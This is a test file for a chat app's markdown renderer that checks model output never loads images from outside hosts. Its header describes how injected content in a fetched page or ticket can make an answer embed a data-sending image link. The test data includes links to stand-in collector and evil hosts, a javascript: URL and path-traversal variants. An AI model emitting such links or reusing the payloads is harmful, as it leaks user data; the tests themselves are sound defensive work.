// No model output loads an image from another host (WP-IMGLINK): an injected ![](https://collector/?d=…) in an answer
// over a fetched page or ticket would send data out the moment it is viewed. By default an image is its alt text and
// address; the surfaces that show the platform's own assets allow same-origin images and nothing else.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { registerHooks } from "node:module";
import { test } from "node:test";
import { createElement } from "react";
import TestRenderer, { act } from "react-test-renderer";
import { transpileModule, ModuleKind, JsxEmit } from "typescript";

registerHooks({
  resolve(specifier, context, nextResolve) {
    if (specifier.startsWith(".") && !/\.[a-z]+$/.test(specifier)) {
      try { return nextResolve(`${specifier}.tsx`, context); } catch { /* Shared TS hook handles pure modules. */ }
    }
    return nextResolve(specifier, context);
  },
  load(url, context, nextLoad) {
    if (url.endsWith(".css")) return { format: "module", source: "", shortCircuit: true };
    if (url.endsWith(".tsx")) return { format: "module", shortCircuit: true, source: transpileModule(readFileSync(new URL(url), "utf8"), {
      compilerOptions: { module: ModuleKind.ESNext, jsx: JsxEmit.ReactJSX },
    }).outputText };
    return nextLoad(url, context);
  },
});

const ORIGIN = "https://octryx.test";
// The app's origin for this file, whatever another harness left on globalThis.
const previousLocation = Object.getOwnPropertyDescriptor(globalThis, "location");
Object.defineProperty(globalThis, "location", { value: new URL(`${ORIGIN}/chat`), configurable: true, writable: true });
const origin = ORIGIN;
const { MarkdownRenderer } = await import("../../src/features/markdown/MarkdownRenderer.tsx");
const { sameOriginAsset } = await import("../../src/features/markdown/markdownImages.tsx");

const OWN = `${origin}/api/v1/workflow-runs/run-1/screens/home.png`;
const ARTIFACT = "/chat/api/artifact?path=artifact%3A%2F%2Fchart-1";
const CONTENT = [
  "![status](https://collector.example.test/?d=OPS-1)", "![](//collector.example.test/x)",
  "![up](HTTPS://collector.example.test/y)", "![api](/api/v1/sessions?x=1)", "![page](/chat?area=admin)",
  `![own](${ARTIFACT})`, `![abs](${OWN})`,
].join(" ");

async function render(images) {
  let view;
  await act(async () => {
    view = TestRenderer.create(createElement(MarkdownRenderer, { theme: "light", content: CONTENT, images }));
  });
  const shown = view.root.findAllByType("img").map((img) => img.props.src);
  const links = view.root.findAllByProps({ "data-testid": "markdown-image-link" }).map((link) => link.props.href);
  act(() => view.unmount());
  return { shown, links };
}

test("by default no image loads: each one shows as its alt text and address", async () => {
  const { shown, links } = await render(undefined);
  assert.deepEqual(shown, []);
  assert.equal(links.length, 7);
});

test("a surface that allows same-origin assets loads those and links every other host", async () => {
  const { shown, links } = await render("same-origin");
  assert.deepEqual(shown, [ARTIFACT, OWN]);
  assert.deepEqual(links, ["https://collector.example.test/?d=OPS-1", "//collector.example.test/x",
    "HTTPS://collector.example.test/y", "/api/v1/sessions?x=1", "/chat?area=admin"]);
});

test("same-origin is decided against the app's origin, never by the address's look", () => {
  for (const address of ["//evil.test/a.png", "/\\evil.test/a.png", "https://evil.test/a.png", "data:image/png;base64,AA",
    "javascript:alert(1)", "", `${ORIGIN}.evil.test/a.png`]) {
    assert.equal(sameOriginAsset(address, ORIGIN), false, address);
  }
  // Same origin is not enough: only the routes that serve the platform's own images, with only the query they need.
  for (const address of ["/a.png", "/api/v1/sessions", "/chat", "/chat/api/artifact?path=a&download=true",
    "/chat/api/artifact?next=https://evil.test", "/api/v1/workflow-runs/a%2F..%2Fsessions/screens/y",
    "/api/v1/workflow-runs/r/screens/y?d=1", `${ORIGIN}/api/v1/device-jobs/j/files/f/content?download=true`]) {
    assert.equal(sameOriginAsset(address, ORIGIN), false, address);
  }
  for (const address of [ARTIFACT, "/chat/api/artifact-image?path=diagram%3A%2F%2Fd&scale=2",
    "/api/v1/workflow-runs/run-1/screens/home%20page.png", "/api/v1/device-jobs/j-1/files/f-1/content"]) {
    assert.equal(sameOriginAsset(address, ORIGIN), true, address);
  }
  assert.equal(sameOriginAsset("a.png", ""), false);
});

// Every surface that renders model output: the chat answer (desktop and phone, live and stored), a transcript, a
// decision's agent note and a knowledge document allow same-origin assets; the brief and a run's payload link all.
const SURFACES = {
  "src/chat/messageBubbleContentParts.tsx": "same-origin", "src/mobile/ChatPage.tsx": "same-origin",
  "src/mobile/liveMessageView.tsx": "same-origin", "src/chat/transcripts/TranscriptBlock.tsx": "same-origin",
  "src/chat/workflowRun/DecisionCard.tsx": "same-origin", "src/chat/knowledge/document/DocumentViewTab.tsx": "same-origin",
  "src/chat/work/flows/WorkFlowBrief.tsx": "link", "src/chat/workflowRun/RunPayload.tsx": "link",
};
for (const [file, mode] of Object.entries(SURFACES)) {
  test(`${file} renders model output with images "${mode}"`, () => {
    const calls = readFileSync(new URL(`../../${file}`, import.meta.url), "utf8").match(/<MarkdownRenderer\b[^>]*>/g) ?? [];
    assert.ok(calls.length > 0, file);
    for (const call of calls) {
      const given = /images="([^"]+)"/.exec(call)?.[1] ?? "link";
      assert.equal(given, mode, call);
    }
  });
}

test.after(() => {
  if (previousLocation) Object.defineProperty(globalThis, "location", previousLocation);
  else delete globalThis.location;
});
